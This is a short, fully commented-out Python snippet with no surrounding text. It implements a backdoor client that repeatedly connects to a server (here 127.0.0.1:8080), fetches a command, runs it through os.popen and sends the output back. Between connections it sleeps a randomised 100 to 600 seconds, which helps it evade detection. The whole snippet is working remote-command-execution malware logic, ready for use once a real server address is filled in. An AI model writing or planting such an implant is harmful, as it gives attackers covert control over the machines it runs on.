# import os , socket , random , time
# while True:
#     client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
#     try:
#         client.connect(('127.0.0.1', 8080))
#         client.send(b"/get_task")
#         command=client.recv(4096)
#         client.settimeout(10)
#         result=os.popen(command.decode('utf-8')).read()
#         result=bytes(result.encode('utf-8'))
#         resp=b"/send_result\n"
#         client.sendall(resp+result)
#         client.close()
#         time.sleep(random.randint(100,600))
#     except Exception as e:
#         time.sleep(10)
#         continue
